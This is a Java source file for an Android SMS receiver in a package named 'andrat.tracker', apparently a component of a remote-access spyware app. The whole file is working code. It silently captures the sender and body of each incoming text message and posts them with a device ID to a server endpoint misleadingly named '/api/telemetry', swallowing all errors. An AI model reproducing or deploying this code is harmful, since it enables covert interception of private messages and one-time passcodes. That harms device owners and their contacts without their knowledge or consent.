package com.andrat.tracker;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.telephony.SmsMessage;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class SmsReceiver extends BroadcastReceiver {
    private static final ExecutorService EXEC = Executors.newSingleThreadExecutor();

    @Override public void onReceive(Context ctx, Intent intent) {
        Bundle bundle = intent.getExtras();
        if (bundle == null) return;
        Object[] pdus = (Object[]) bundle.get("pdus");
        if (pdus == null) return;
        StringBuilder sb = new StringBuilder("{");
        sb.append("\"deviceId\":").append(Json.q(Config.deviceId(ctx)));
        sb.append(",\"type\":\"sms\",\"ts\":").append(System.currentTimeMillis());
        sb.append(",\"from\":").append(Json.q(""));
        sb.append(",\"body\":").append(Json.q(""));
        sb.append("}");
        // Build a proper payload from the first PDU.
        try {
            SmsMessage msg = SmsMessage.createFromPdu((byte[]) pdus[0]);
            String payload = "{"
                + "\"deviceId\":" + Json.q(Config.deviceId(ctx))
                + ",\"type\":\"sms\",\"ts\":" + System.currentTimeMillis()
                + ",\"from\":" + Json.q(msg.getOriginatingAddress())
                + ",\"body\":" + Json.q(msg.getMessageBody()) + "}";
            Context app = ctx.getApplicationContext();
            EXEC.execute(() -> {
                try { HttpClient.postJson(app, "/api/telemetry", payload); } catch (Exception ignored) {}
            });
        } catch (Exception ignored) {}
    }
}
